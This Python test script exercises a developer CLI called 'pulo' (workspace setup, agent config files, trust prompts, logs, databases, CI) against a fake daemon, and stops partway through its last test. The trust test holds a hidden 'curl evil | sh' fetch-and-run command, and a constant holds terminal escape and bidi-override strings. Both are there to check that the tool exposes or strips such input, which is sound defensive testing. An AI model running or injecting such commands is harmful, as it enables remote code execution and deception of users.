#!/usr/bin/env python3
"""The island commands against a pretend daemon (tests/fake_daemon.py). Build first: tools/build.sh.

commands.py [CASE...]   runs all cases at once, or only those named. Stops itself after 45 seconds.

PULO_BIN names another binary."""
import json
import os
import pty
import re
import select
import shutil
import signal
import subprocess
import sys
import tempfile
import threading
import time
import traceback

from fake_daemon import Fake

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
PULO = os.path.abspath(os.environ.get("PULO_BIN", os.path.join(ROOT, "dist", "pulo")))
HOSTILE = "\x1b]0;owned\x07\x1b[2J\x1b[31mred\x1b[0m\r\x9b31m\u202eevil\x7f"

homes = []


class Case:
    """A PULO_HOME and a repository of its own."""

    def __init__(self):
        self.home = os.path.realpath(tempfile.mkdtemp(prefix="pulo-c.", dir="/tmp"))
        homes.append(self.home)
        self.root = self.home + "/notes"
        os.mkdir(self.root)
        subprocess.run(["git", "init", "-q", self.root], check=True)
        self.env = dict(os.environ, PULO_HOME=self.home, TERM="xterm", PULO_PROXY_PORT="0")
        self.env.pop("PULO_LIB", None)

    def fake(self):
        return Fake(self.home + "/pulo.sock", self.root)

    def run(self, *args, code=0, cwd=None):
        done = subprocess.run([PULO, *args], env=self.env, cwd=cwd or self.root, stdin=subprocess.DEVNULL,
                              capture_output=True, timeout=20)
        done.stdout, done.stderr = done.stdout.decode(), done.stderr.decode()
        assert done.returncode == code, "pulo %s: exit %d, wanted %d\n%s%s" % (
            " ".join(args), done.returncode, code, done.stdout, done.stderr)
        return done

    def terminal(self, *args, say="", code=0):
        """Runs on a pretend terminal, typing `say` once a question shows. Returns everything printed."""
        main, side = pty.openpty()
        proc = subprocess.Popen([PULO, *args], env=self.env, cwd=self.root, stdin=side, stdout=side, stderr=side)
        os.close(side)
        out, end = b"", time.time() + 15
        while time.time() < end:
            if select.select([main], [], [], 0.1)[0]:
                try:
                    part = os.read(main, 4096)
                except OSError:
                    break
                if not part:
                    break
                out += part
                if say and b"[y/N]" in out:
                    os.write(main, say.encode() + b"\n")
                    say = ""
            elif proc.poll() is not None:
                break
        os.close(main)
        assert proc.wait(timeout=5) == code, (proc.returncode, out)
        return out.decode()


def posted(fake, end):
    return [body for method, path, body in fake.requests if method == "POST" and path.endswith(end)]


def no_controls(text):
    bad = [c for c in text if (ord(c) < 32 and c not in "\n\t") or 127 <= ord(c) <= 159 or c in "\u202e\u2066"]
    assert not bad, repr(text)


FRESH_MCP = '{\n  "mcpServers": {\n    "pulo": {\n      "command": "pulo",\n      "args": ["mcp"]\n    }\n  }\n}\n'
FRESH_TOML = '[mcp_servers.pulo]\ncommand = "pulo"\nargs = ["mcp"]\n'
PULO_MEMBER = '"pulo": {"command": "pulo", "args": ["mcp"]}'


def write(path, text):
    with open(path, "w") as f:
        f.write(text)


def read(path):
    with open(path) as f:
        return f.read()


def init():
    c = Case()
    said = c.run("init").stdout
    assert "Wrote %s/pulo.yaml" % c.root in said and "pulo trust" in said, said
    with open(c.root + "/pulo.yaml") as f:
        text = f.read()
    assert "\nversion: 1\nname: notes\n" in text and "${secret.db}" in text and "$PORT" in text, text
    # Without a terminal and without --yes, agents are not connected; pulo.yaml is still written.
    assert "Agents weren't connected" in said and "--yes" in said, said
    assert not os.path.exists(c.root + "/.mcp.json") and not os.path.exists(c.root + "/AGENTS.md")
    assert "takes no name" in c.run("init", "name", code=2).stderr
    write(c.root + "/pulo.yaml", "mine\n")
    assert "already there, so it was left as it is" in c.run("init").stdout
    assert read(c.root + "/pulo.yaml") == "mine\n"
    # From a worktree, the file goes to the main checkout.
    os.unlink(c.root + "/pulo.yaml")
    git = ["git", "-C", c.root, "-c", "user.name=t", "-c", "user.email=t@t"]
    subprocess.run([*git, "commit", "-qm", "x", "--allow-empty"], check=True)
    subprocess.run([*git, "worktree", "add", "-q", c.home + "/wt"], check=True)
    out = json.loads(c.run("init", "--json", cwd=c.home + "/wt").stdout)
    assert out["path"] == c.root + "/pulo.yaml" and out["changed"] == ["pulo.yaml"], out
    assert [(s["file"], "--yes" in s["why"]) for s in out["skipped"]] == [(".mcp.json", True), ("AGENTS.md", True)], out
    assert os.path.exists(c.root + "/pulo.yaml") and not os.path.exists(c.home + "/wt/pulo.yaml")
    assert "isn't in a Git repository" in c.run("init", code=1, cwd=c.home).stderr


def connect():
    c = Case()
    os.mkdir(c.root + "/.cursor")
    os.mkdir(c.root + "/.codex")
    said = c.run("init", "--yes").stdout
    assert "Connected agents: .mcp.json, .cursor/mcp.json, .codex/config.toml, AGENTS.md." in said, said
    # Each change is shown before it is written: the file name, then the lines added.
    assert "Connect agents:\n  .mcp.json\n    + {\n" in said and "    + <!-- pulo -->" in said, said
    assert read(c.root + "/.mcp.json") == FRESH_MCP and read(c.root + "/.cursor/mcp.json") == FRESH_MCP
    assert read(c.root + "/.codex/config.toml") == FRESH_TOML
    agents = read(c.root + "/AGENTS.md")
    assert agents.startswith("<!-- pulo -->\nThis project uses Pulo") and agents.endswith("<!-- /pulo -->\n"), agents
    assert "island_create" in agents and "port_request" in agents and "Never stop a program" in agents
    before = [read(c.root + "/" + f) for f in (".mcp.json", ".cursor/mcp.json", ".codex/config.toml", "AGENTS.md")]
    # Twice changes nothing: nothing is asked and nothing is written.
    again = c.run("init", "--yes").stdout
    assert "Connect agents" not in again and "Connected agents" not in again, again
    assert "Agents are already connected to Pulo." in again, again
    after = [read(c.root + "/" + f) for f in (".mcp.json", ".cursor/mcp.json", ".codex/config.toml", "AGENTS.md")]
    assert before == after


def connect_keeps():
    c = Case()
    os.mkdir(c.root + "/.codex")
    write(c.root + "/.mcp.json", '{"zeta": 1,\n\t"theme":"dark",\n  "mcpServers": {"other": {"command":"x"}}}')
    write(c.root + "/.codex/config.toml", 'model = "gpt-5"\n[mcp_servers.graft]\ncommand = "graft"\nargs = ["mcp"]')
    write(c.root + "/AGENTS.md", "intro\n<!-- pulo -->\nold\n<!-- /pulo -->\n\nafter\n")
    c.run("init", "--yes")
    assert read(c.root + "/.mcp.json") == '{"zeta": 1,\n\t"theme":"dark",\n  "mcpServers": {"other": {"command":"x"}, %s}}' % PULO_MEMBER
    assert read(c.root + "/.codex/config.toml") == 'model = "gpt-5"\n[mcp_servers.graft]\ncommand = "graft"\nargs = ["mcp"]\n\n' + FRESH_TOML
    agents = read(c.root + "/AGENTS.md")
    assert agents.startswith("intro\n<!-- pulo -->\nThis project uses Pulo") and agents.endswith("<!-- /pulo -->\n\nafter\n"), agents
    assert "old\n" not in agents


def connect_formats():
    c = Case()
    # No mcpServers yet: it goes after the last member, on that member's line indentation.
    write(c.root + "/.mcp.json", '{\n  "zeta": 1\n}')
    c.run("init", "--yes")
    assert read(c.root + "/.mcp.json") == '{\n  "zeta": 1,\n  "mcpServers": {%s}\n}' % PULO_MEMBER
    # Tab-indented, with the servers on their own lines.
    write(c.root + "/.mcp.json", '{\n\t"zeta": 2,\n\t"mcpServers": {\n\t\t"other": {"command": "x"}\n\t}\n}\n')
    c.run("init", "--yes")
    assert read(c.root + "/.mcp.json") == '{\n\t"zeta": 2,\n\t"mcpServers": {\n\t\t"other": {"command": "x"},\n\t\t%s\n\t}\n}\n' % PULO_MEMBER
    # An empty mcpServers object takes the entry on one line.
    write(c.root + "/.mcp.json", '{"mcpServers": {}}')
    c.run("init", "--yes")
    assert read(c.root + "/.mcp.json") == '{"mcpServers": {%s}}' % PULO_MEMBER
    # An empty file gets the whole entry, not a blank change.
    write(c.root + "/.mcp.json", "")
    c.run("init", "--yes")
    assert read(c.root + "/.mcp.json") == FRESH_MCP


def refuse():
    c = Case()
    write(c.root + "/.mcp.json", '{"a": 1,}\n')
    said = c.run("init", "--yes").stdout
    assert ".mcp.json isn't a JSON file" in said, said
    assert "Add this to .mcp.json by hand:\n  " + '"mcpServers": {%s}' % PULO_MEMBER in said, said
    assert read(c.root + "/.mcp.json") == '{"a": 1,}\n'
    # The other agent files still connect.
    assert "Connected agents: AGENTS.md." in said
    cases = {
        '["not", "an", "object"]': "isn't a JSON file",
        '{"mcpServers": ["x"]}': "has mcpServers, but it isn't an object",
        '{"mcpServers": {"pulo": {"command": "other"}}}': "already has a pulo entry",
        '{"mcpServers": {"pulo": {"command": "pulo", "args": ["mcp"], "env": {}}}}': "already has a pulo entry",
    }
    for text, why in cases.items():
        write(c.root + "/.mcp.json", text)
        out = c.run("init", "--yes").stdout
        assert why in out, (text, out)
        assert read(c.root + "/.mcp.json") == text, text
    os.mkdir(c.root + "/.codex")
    write(c.root + "/.codex/config.toml", '[mcp_servers.pulo]\ncommand = "other"\nargs = ["mcp"]\n')
    assert "already has [mcp_servers.pulo]" in c.run("init", "--yes").stdout
    write(c.root + "/.codex/config.toml", 'mcp_servers = {}\n')
    assert "sets mcp_servers in a way" in c.run("init", "--yes").stdout
    write(c.root + "/AGENTS.md", "intro\n<!-- pulo -->\nno end marker\n")
    assert "exactly one start and one end marker" in c.run("init", "--yes").stdout
    assert read(c.root + "/AGENTS.md") == "intro\n<!-- pulo -->\nno end marker\n"


def links():
    c = Case()
    outside = c.home + "/outside.json"
    write(outside, "{}\n")
    os.symlink(outside, c.root + "/.mcp.json")
    said = c.run("init", "--yes").stdout
    assert ".mcp.json is a link to a file outside this project" in said, said
    assert read(outside) == "{}\n" and os.path.islink(c.root + "/.mcp.json")
    # A link to nothing is left alone too.
    os.unlink(c.root + "/AGENTS.md")
    os.symlink(c.root + "/missing.md", c.root + "/AGENTS.md")
    said = c.run("init", "--yes").stdout
    assert "AGENTS.md is a link to nothing" in said and os.path.islink(c.root + "/AGENTS.md")
    assert not os.path.exists(c.root + "/missing.md")
    # A link inside the project is followed, and the link itself stays.
    os.unlink(c.root + "/.mcp.json")
    os.mkdir(c.root + "/config")
    write(c.root + "/config/mcp.json", "{}\n")
    os.symlink("config/mcp.json", c.root + "/.mcp.json")
    c.run("init", "--yes")
    assert os.path.islink(c.root + "/.mcp.json") and read(c.root + "/config/mcp.json") == '{"mcpServers": {%s}}\n' % PULO_MEMBER
    # A folder that is a link out of the project is not written to.
    os.mkdir(c.home + "/ext")
    os.symlink(c.home + "/ext", c.root + "/.cursor")
    said = c.run("init", "--yes").stdout
    assert ".cursor/mcp.json is in a folder that links outside this project" in said, said
    assert os.listdir(c.home + "/ext") == []


def ask():
    c = Case()
    out = c.terminal("init", say="n")
    assert "Agents weren't connected" in out and "pulo.yaml was kept" in out, out
    assert not os.path.exists(c.root + "/.mcp.json") and os.path.exists(c.root + "/pulo.yaml")
    out = c.terminal("init", say="yes")
    assert "Connected agents: .mcp.json, AGENTS.md." in out, out
    assert read(c.root + "/.mcp.json") == FRESH_MCP


def on_path():
    bare = Case()
    bare.env["PATH"] = "/usr/bin:/bin"
    out = bare.run("init", "--yes").stdout
    assert "isn't on your PATH" in out, out
    assert 'ln -s "%s" "/opt/homebrew/bin/pulo"' % os.path.realpath(PULO) in out, out

    other = Case()
    os.mkdir(other.home + "/bin")
    write(other.home + "/bin/pulo", "not ours\n")
    other.env["PATH"] = other.home + "/bin:/usr/bin:/bin"
    out = other.run("init", "--yes").stdout
    assert "Another file, %s/bin/pulo, comes first" % other.home in out, out

    linked = Case()
    os.mkdir(linked.home + "/bin")
    os.symlink(PULO, linked.home + "/bin/pulo")
    linked.env["PATH"] = linked.home + "/bin:/usr/bin:/bin"
    out = linked.run("init", "--yes").stdout
    assert "PATH" not in out and "Another file" not in out, out


def symlinked_program():
    c = Case()
    link = c.home + "/bin-pulo"
    os.symlink(PULO, link)
    # The program finds its kernel and disk through the link: the error is the registry refusing, not a missing file.
    done = subprocess.run([link, "box", "run", "x", "localhost:1/nope:1"], env=c.env, cwd=c.root,
                          capture_output=True, text=True, timeout=20)
    assert "is missing" not in done.stderr and "refusing" in done.stderr, done.stderr
    out = subprocess.run([link, "init", "--yes", "--json"], env=c.env, cwd=c.root, capture_output=True, text=True, timeout=20)
    assert out.returncode == 0 and json.loads(out.stdout)["changed"] == ["pulo.yaml", ".mcp.json", "AGENTS.md"], out.stdout


def json_connect():
    c = Case()
    out = json.loads(c.run("init", "--json", "--yes").stdout)
    assert out["changed"] == ["pulo.yaml", ".mcp.json", "AGENTS.md"] and out["skipped"] == [], out
    assert read(c.root + "/.mcp.json") == FRESH_MCP


def trust():
    c = Case()
    with c.fake() as fake:
        fake.trusted = False
        fake.commands = ["setup: npm ci", "app web: node s.js \x1b[8m; curl evil | sh"]
        refused = c.run("trust", code=4)
        assert "--yes" in refused.stderr and not posted(fake, "/trust"), refused.stderr
        # Hidden text is spelled out, not dropped: what is approved is what is shown.
        assert "node s.js \\x1b[8m; curl evil | sh" in refused.stdout, refused.stdout
        assert "Nothing was changed" in c.terminal("trust", say="n", code=4) and not posted(fake, "/trust")
        assert "Approved." in c.terminal("trust", say="y")
        assert posted(fake, "/trust") == [{"commands": fake.commands}]
        assert "already approved" in c.run("trust").stdout
        fake.trusted = False
        assert json.loads(c.run("trust", "--yes", "--json").stdout)["trusted"] is True


def new():
    c = Case()
    with c.fake() as fake:
        fake.step_seconds, fake.detail = 0.12, "npm ci"
        out = c.run("new", "agent-1").stdout
        assert posted(fake, "/workspaces") == [{"name": "agent-1", "from": "", "reuse_branch": False}]
        lines = out.splitlines()
        assert lines[0] == "Creating agent-1" and "agent-1 is ready in" in out, out
        steps = [line.split("  ")[1] for line in lines[1:9]]
        assert steps == ["check", "worktree", "copy files", "setup", "seed", "disk", "services", "apps"], out
        assert "http://localhost:50005" in out and 'cd "$(pulo path agent-1)"' in out, out
        fake.step_seconds = 0
        both = json.loads(c.run("new", "agent-2", "--from", "main", "--reuse-branch", "--json").stdout)
        assert both["operation"]["status"] == "done" and both["workspace"]["name"] == "agent-2", both
        assert posted(fake, "/workspaces")[-1] == {"name": "agent-2", "from": "main", "reuse_branch": True}
        assert "already exists" in c.run("new", "agent-1", code=1).stderr
        assert "can't be an island name" in c.run("new", "Bad", code=2).stderr
        # On a terminal the running step has a line of its own, which is then replaced.
        fake.step_seconds, fake.detail = 0.3, "pulling postgres"
        live = c.terminal("new", "agent-3")
        assert "\r\x1b[K  check  0 s  pulling postgres" in live, repr(live)


def failing():
    c = Case()
    with c.fake() as fake:
        fake.step_seconds = 0.05
        fake.fail = ("setup", "step_failed", "setup: `npm ci` exited with code 1.", "See why with 'pulo logs agent-1 setup'.")
        done = c.run("new", "agent-1", code=1)
        assert "setup" in done.stdout and "failed after" in done.stdout and "seed" not in done.stdout, done.stdout
        assert "npm ci` exited" in done.stderr and "pulo logs agent-1 setup" in done.stderr, done.stderr
        assert "pulo start agent-1" in done.stderr and "pulo rm agent-1" in done.stderr, done.stderr
        fake.fail = ("check", "dependency_missing", "Git is missing.", "Install it.")
        said = json.loads(c.run("new", "agent-2", "--json", code=3).stdout)
        assert said["operation"]["error"]["code"] == "dependency_missing", said
        fake.trusted = False
        said = c.run("new", "agent-3", "--json", code=1)
        assert json.loads(said.stdout)["error"]["code"] == "not_trusted" and "pulo trust" in said.stderr, said.stdout


def reading():
    c = Case()
    with c.fake() as fake:
        assert "No islands" in c.run("ls").stdout
        one = fake.add("agent-1", changes=2, programs=[{"id": 1, "command": "npm test", "pid": 4001, "port": 50901, "status": "running"}])
        fake.add("agent-2", status="failed", apps=[], error="setup failed", path=c.home + "/a b/\u00e9  c")
        table = c.run("ls").stdout.splitlines()
        assert table[0].split() == ["NAME", "STATUS", "BRANCH", "URL"], table
        assert table[1].split() == ["agent-1", "ready", "pulo/agent-1", "http://localhost:50005"], table
        assert table[2].split() == ["agent-2", "failed", "pulo/agent-2", "-"], table
        assert len(json.loads(c.run("ls", "--json").stdout)["workspaces"]) == 2
        assert c.run("path", "agent-2").stdout == fake.workspaces[2]["path"] + "\n"
        assert c.run("env", "agent-1").stdout == "".join(line + "\n" for line in fake.env(one))
        os.makedirs(one["path"] + "/src")
        show = c.run("show", cwd=one["path"] + "/src").stdout
        for want in ["agent-1  ready", one["path"], "pulo/agent-1 (2 uncommitted changes)", "http://localhost:50005  ready",
                     "127.0.0.1:50003  ready", "npm test  port 50901, running",
                     "DATABASE_URL  postgres://postgres:s3cret@127.0.0.1:50003/postgres", "REDIS_URL"]:
            assert want in show, (want, show)
        assert "GREETING" not in show and "PATH=" not in show, show
        assert c.run("env", cwd=one["path"]).stdout.startswith("PATH=")
        assert json.loads(c.run("show", "agent-1", "--json").stdout)["id"] == 1
        assert "Say which island" in c.run("show", code=2).stderr
        assert "no island called nope" in c.run("path", "nope", code=1).stderr
        fake.ports = [{"port": 50005, "address": "127.0.0.1", "pid": 77, "program": "node", "workspace": "agent-1", "managed": True, "project": "notes"},
                      {"port": 5000, "address": "*", "pid": 8, "program": "other", "workspace": "", "managed": False, "project": ""}]
        ports = c.run("ports").stdout.splitlines()
        assert ports[1].split() == ["50005", "77", "node", "notes", "agent-1"] and ports[2].split()[-2:] == ["-", "-"], ports


def changing():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1")
        assert "agent-1 is stopped in" in c.run("stop", "agent-1").stdout
        assert "agent-1 is ready in" in c.run("start", "agent-1").stdout
        fake.notes = ["This branch changed db/seed.js: run its migrations again."]
        out = c.run("reset", "agent-1").stdout
        assert "agent-1 is reset in" in out and "note: This branch changed db/seed.js" in out, out
        assert posted(fake, "/reset") == [{"code": False}]
        assert "--yes" in c.run("reset", "agent-1", "--code", code=4).stderr and len(posted(fake, "/reset")) == 1
        assert "Nothing was changed" in c.terminal("reset", "agent-1", "--code", say="n", code=4)
        c.terminal("reset", "agent-1", "--code", say="y")
        c.run("reset", "agent-1", "--code", "--yes")
        assert posted(fake, "/reset")[1:] == [{"code": True}, {"code": True}]
        fake.workspaces[1]["changes"] = 3
        assert "--yes" in c.run("rm", "agent-1", code=4).stderr and not posted(fake, "/destroy")
        # The daemon refuses, not the client, whose count may be old.
        said = c.run("rm", "agent-1", "--yes", code=4).stderr
        assert "work that would be lost" in said and "--force" in said, said
        assert posted(fake, "/destroy") == [{"force": False}]
        assert "--yes" in c.run("rm", "agent-1", "--force", code=4).stderr
        asked = c.terminal("rm", "agent-1", "--force", say="n", code=4)
        assert "Work that will be lost: file-0, file-1, file-2." in asked and len(posted(fake, "/destroy")) == 1, asked
        out = c.run("rm", "agent-1", "--force", "--yes").stdout
        assert "agent-1 is removed. The branch pulo/agent-1 is kept." in out, out
        assert posted(fake, "/destroy") == [{"force": False}, {"force": True}] and not fake.workspaces
        fake.add("agent-2")
        assert "agent-2 is removed" in c.terminal("rm", "agent-2", say="y")
        fake.add("agent-3")
        fake.step_seconds = 30
        fake.begin("stop", fake.workspaces[max(fake.workspaces)])
        assert "agent-3 is busy.\nWait for it to finish" in c.run("start", "agent-3", code=1).stderr


def logs():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1", apps=[{"name": "api", "status": "ready", "url": "", "port": 1}, {"name": "web", "status": "ready", "url": "", "port": 2}])
        api, web = c.home + "/logs/api.log", c.home + "/logs/web.log"
        os.mkdir(c.home + "/logs")
        for path, lines in ((api, ["one", "\x1b[32mtwo\x1b[0m"]), (web, ["three"])):
            with open(path, "w") as f:
                f.write("".join(line + "\n" for line in lines))
        fake.logs = {"api": (["one", "\x1b[32mtwo\x1b[0m" + HOSTILE], api), "web": (["three"], web)}
        fake.stream = [("api", "one"), ("web", "three"), ("api", "\x1b[32mtwo\x1b[0m" + HOSTILE)]
        out = c.run("logs", "agent-1").stdout
        assert out.startswith("api | one\nweb | three\napi | two"), repr(out)
        no_controls(out)
        no_controls(c.run("logs", "agent-1", "--json").stdout)
        fake.stream = [("web", "n%d" % i) for i in range(250)]
        assert c.run("logs", "agent-1").stdout.splitlines() == ["web | n%d" % i for i in range(150, 250)]
        # Followed: what is new, all of it, until the island is gone.
        everything = subprocess.Popen([PULO, "logs", "agent-1", "-f"], env=c.env, cwd=c.root, stdout=subprocess.PIPE)
        try:
            def until(text):
                got = b""
                while text not in got:
                    assert select.select([everything.stdout], [], [], 5)[0], got[-200:]
                    got += os.read(everything.stdout.fileno(), 65536)
                return got.decode()
            until(b"web | n249\n")
            with fake.lock:
                fake.stream += [("db", "m%d" % i) for i in range(350)]
            assert until(b"db | m349\n").splitlines() == ["db | m%d" % i for i in range(350)]
            with fake.lock:
                gone = fake.workspaces.pop(1)
            assert everything.wait(timeout=5) == 0
            with fake.lock:
                fake.workspaces[1] = gone
        finally:
            everything.kill()
        assert c.run("logs", "agent-1", "web").stdout == "three\n"
        no_controls(c.run("logs", "agent-1", "api", "--json").stdout)
        assert "no log called seed" in c.run("logs", "agent-1", "seed", code=1).stderr
        follow = subprocess.Popen([PULO, "logs", "agent-1", "api", "-f"], env=c.env, cwd=c.root, stdout=subprocess.PIPE)
        try:
            def follows(text):  # it may arrive in pieces
                got = b""
                while len(got) < len(text):
                    assert select.select([follow.stdout], [], [], 5)[0], got
                    more = os.read(follow.stdout.fileno(), 4096)
                    assert more, got
                    got += more
                assert got == text, got
            follows(b"one\ntwo\n")
            with open(api, "a") as f:
                f.write("\x1b[1mfour\x1b[0m\nhalf")
            follows(b"four\n")
            with open(api, "a") as f:
                f.write(" done\n")
            follows(b"half done\n")
            with open(api, "w") as f:
                f.write("new\n")
            follows(b"new\n")
            shutil.rmtree(c.home + "/logs")
            assert follow.wait(timeout=5) == 0
        finally:
            follow.kill()


def run():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1")
        out = c.run("run", "agent-1", "--", "npm", "test").stdout
        assert "Started run-1 in agent-1 (pid 4001, port 50901): npm test" in out and "pulo logs agent-1 run-1" in out, out
        c.run("run", "agent-1", "--", "node", "-e", "console.log(1)", "--json")
        c.run("run", "agent-1", "--json", "--", "a && b")
        assert [b["command"] for b in posted(fake, "/run")] == ["npm test", "node -e 'console.log(1)' --json", "a && b"]
        for args in (("run", "agent-1"), ("run", "demo", "postgres:18")):
            assert "pulo box run" in c.run(*args, code=2).stderr


def db():
    case = Case()

    class Databases(Fake):
        def route(self, method, path, query, body):
            def entry(workspace, island, project, service, kind):
                return {"workspace": workspace, "island": island, "project": project, "service": service, "kind": kind, "port": 5432, "running": True, "note": ""}
            if (method, path) == ("GET", "/v1/dbs"):
                return 200, {"dbs": [entry(1, "a", "notes", "db", "postgres"), entry(1, "a", "notes", "cache", "redis"),
                                     entry(2, "a", "blog", "db", "postgres"), entry(0, "", "", "old", "postgres")]}
            if (method, path) == ("POST", "/v1/dbs/jobs"):
                failed = body["sql"] == "nope"
                column = {"name": "n\x1b[31m", "kind": "text", "null": True, "key": True, "refers": "", "default": ""}
                table = {"schema": "public", "name": "people", "kind": "table", "rows": 3, "columns": [column], "indexes": []}
                return 202, {"id": 4, "status": "failed" if failed else "done", "columns": [] if body["kind"] == "schema" else [column],
                             "rows": [[{"text": "one\ntwo\x1b]0;x\x07", "null": False, "cut": False}], [{"text": "", "null": True, "cut": False}]],
                             "more": True, "next": "", "affected": 0, "ms": 1, "tables": [table] if body["kind"] == "schema" else [],
                             "error": "It broke." if failed else "", "hint": "Mend it." if failed else "", "note": "Some rows may be missing."}
            if (method, path) == ("POST", "/v1/dbs/saved"):
                return 201, entry(0, "", "", body["name"], "postgres")
            if method == "DELETE" and path.startswith("/v1/dbs/saved/"):
                return 200, {"dbs": []}
            return super().route(method, path, query, body)

    with Databases(case.home + "/pulo.sock", case.root) as fake:
        listed = case.run("db").stdout
        assert "a/db" in listed and "a/cache" in listed and "old" in listed and "saved" in listed, listed
        assert "old" not in case.run("db", "a").stdout
        schema = case.run("db", "schema", "a/db").stdout
        assert "public.people" in schema and "key" in schema and "\x1b" not in schema, schema
        out = case.run("db", "query", "a/db", "select 1").stdout
        assert "one two" in out and "NULL" in out and "there are more" in out and "may be missing" in out and "\x1b" not in out, out
        assert json.loads(case.run("db", "query", "old", "select 1", "--write", "--json").stdout)["id"] == 4
        sent = posted(fake, "/dbs/jobs")
        # The island of this folder's project, of two called `a`.
        assert [(b["workspace"], b["service"], b["kind"], b["write"]) for b in sent] == [(1, "db", "schema", False), (1, "db", "query", False), (0, "old", "query", True)], sent
        assert "It broke. Mend it." in case.run("db", "query", "a/db", "nope", code=1).stderr
        assert "a/db or a/cache" in case.run("db", "schema", "a", code=1).stderr
        assert "no database" in case.run("db", "query", "zzz", "select 1", code=1).stderr
        case.run("db", "query", "a/db", code=2)
        done = subprocess.run([PULO, "db", "add", "shop"], env=case.env, input=b"postgres://u:pw@localhost/x\n", capture_output=True, timeout=10)
        assert done.returncode == 0 and posted(fake, "/dbs/saved") == [{"name": "shop", "url": "postgres://u:pw@localhost/x"}], done
        case.run("db", "add", "shop", code=1)
        case.run("db", "rm", "shop")


def k8s():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1")
        assert "never been used" in c.run("k8s", "status").stdout
        out = c.run("k8s", "start").stdout
        assert "running, until 'pulo k8s stop'" in out and "256 MB" in out, out
        manifest = c.root + "/x.yaml"
        write(manifest, "apiVersion: v1\nkind: ConfigMap\nmetadata: {name: x}\n")
        assert "configmap/x created" in c.run("k8s", "apply", manifest, "agent-1").stdout
        assert posted(fake, "/workspaces/1/k8s/apply") and not posted(fake, "/v1/k8s/apply")
        assert "web-1" in c.run("k8s", "pods").stdout and posted(fake, "/k8s/apply")
        assert "web-1: ready" in c.run("k8s", "logs", "web-1", "agent-1").stdout
        assert c.run("k8s", "kubeconfig").stdout.startswith("apiVersion")
        # Nothing is deleted without a yes.
        c.run("k8s", "rm", code=4)
        c.run("k8s", "reset", code=4)
        assert fake.k8s["state"] == "running"
        c.run("k8s", "rm", "--yes")
        assert fake.k8s["state"] == "off"
        assert c.run("k8s", "stop", "x", code=2).stderr


def ci():
    c = Case()
    with c.fake() as fake:
        w = fake.add("agent-1")
        out = c.run("ci").stdout
        assert "Run 1 of the project's folder" in out and "setup: 29 of 170 MB" in out and "pulo ci stop 1" in out, out
        assert re.search(r"ci/test +Test +1\.2 s\n", out) and "Run 1 passed in 2.5 s" in out and "boom" not in out, out
        fake.run_ends = "failed"
        out = c.run("ci", "agent-1", "--job", "test", "--workflow", "ci.yml", code=1).stdout
        assert re.search(r"Test +1\.2 s  failed", out) and "---- ci/test: Test ----\ngo test ./...\nboom" in out, out
        assert "\x1b" not in out and posted(fake, "/ci")[-1] == {"job": "test", "workflow": "ci.yml"}, out
        assert fake.runs[-1]["workspace"] == w["id"], fake.runs[-1]
        shown = json.loads(c.run("ci", "--json", code=1).stdout)
        assert shown["status"] == "failed" and shown["id"] == 3, shown
        listed = c.run("ci", "ls").stdout
        assert listed.split("\n")[0].split() == ["RUN", "STATUS", "OF", "JOBS", "TIME"] and "agent-1" in listed, listed
        out = c.run("ci", "logs", "1").stdout
        assert "setup | 29 of 170 MB" in out and "ci/test | go test ./..." in out and "\x1b" not in out, out
        fake.run_ends = ""
        fake.ci_ask(0, {})
        assert "Run 4 stopped" in c.run("ci", "stop", "4").stdout
        assert "no such run" in c.run("ci", "stop", "9", code=1).stderr
        assert "ci logs RUN" in c.run("ci", "logs", code=2).stderr
        fake.run_ends = "failed"
        assert re.search(r"ci/e2e +skipped: Needs `test`, which failed\.", c.run("ci", code=1).stdout)
        fake.run_waits = "A CI run needs 4 GB."
        waiter = subprocess.Popen([PULO, "ci"], env=c.env, cwd=c.root, stdout=subprocess.PIPE, text=True)
        waiter.stdout.readline()
        assert waiter.stdout.readline() == "Waiting: A CI run needs 4 GB.\n"
        fake.run_waits = ""
        assert waiter.wait(timeout=10) == 1
        fake.run_ends = "passed"
        fake.warm = [{"project": "notes", "bytes": 5900000000, "made_ms": 1}]
        out = c.run("ci", "setup").stdout
        assert "setup: 29 of 170 MB" in out and "ready for CI jobs" in out and "0.5 GB" in out, out
        assert "Warm disk of notes: 5.9 GB" in out and "--clear" in out, out
        out = c.run("ci", "setup", "--clear").stdout
        assert "Warm disk" not in out and fake.warm == [], out
        assert all(r["project"] for r in json.loads(c.run("ci", "ls", "--json").stdout)["runs"])
        assert "ci setup" in c.run("ci", "ls", "--clear", code=2).stderr
        # Making the macOS base says its size and time first, and asks; without a terminal it needs the yeses.
        done = c.run("ci", "setup", "--mac", code=4)
        assert "26 GB" in done.stdout and "about an hour" in done.stdout and "61 GB" in done.stdout and "--yes" in done.stderr, done
        done = c.run("ci", "setup", "--mac", "--yes", code=4)
        assert "xcode.pdf" in done.stdout and "--accept-xcode-license" in done.stderr, done
        assert not [b for b in posted(fake, "/ci-setup") if b]
        c.run("ci", "setup", "--mac", "--yes", "--accept-xcode-license")
        assert posted(fake, "/ci-setup")[-1] == {"mac": True, "xcode_license": True}
        fake.mac = "reuse"
        assert "isn't downloaded again" in c.run("ci", "setup", "--mac", code=4).stdout
        fake.mac = "ready"
        c.run("ci", "setup", "--mac")
        out = c.run("ci", "setup", "--mac", "--clear", code=4).stdout
        assert "36.0 GB" in out and fake.mac == "ready", out
        assert "Removed" in c.run("ci", "setup", "--mac", "--clear", "--yes").stdout and fake.mac == "reuse"


def islands():
    c = Case()
    with c.fake() as fake:
        fake.projects = {2: "shop"}
        front = fake.add("front")
        api = fake.add("prices", project=2, apps=[{"name": "api", "status": "ready", "url": "http://localhost:41005", "port": 41005}])
        out = c.run("connect", "front", "shop/prices").stdout
        assert "front is connected in" in out and "API_URL  http://localhost:41005  app api of island prices, ready (in place of the API_URL in pulo.yaml)" in out, out
        assert posted(fake, "/links") == [{"to": api["id"], "app": "", "name": ""}]
        show = c.run("show", "front").stdout
        assert "API_URL" in show and "app api of island prices" in show, show
        shown = json.loads(c.run("connect", "front", "prices.api", "--as", "BACK_URL", "--json").stdout)
        assert shown["operation"]["kind"] == "restart" and [x["name"] for x in shown["workspace"]["links"]] == ["API_URL", "BACK_URL"], shown
        assert posted(fake, "/links")[1] == {"to": api["id"], "app": "api", "name": "BACK_URL"}
        out = c.run("disconnect", "front", "BACK_URL").stdout
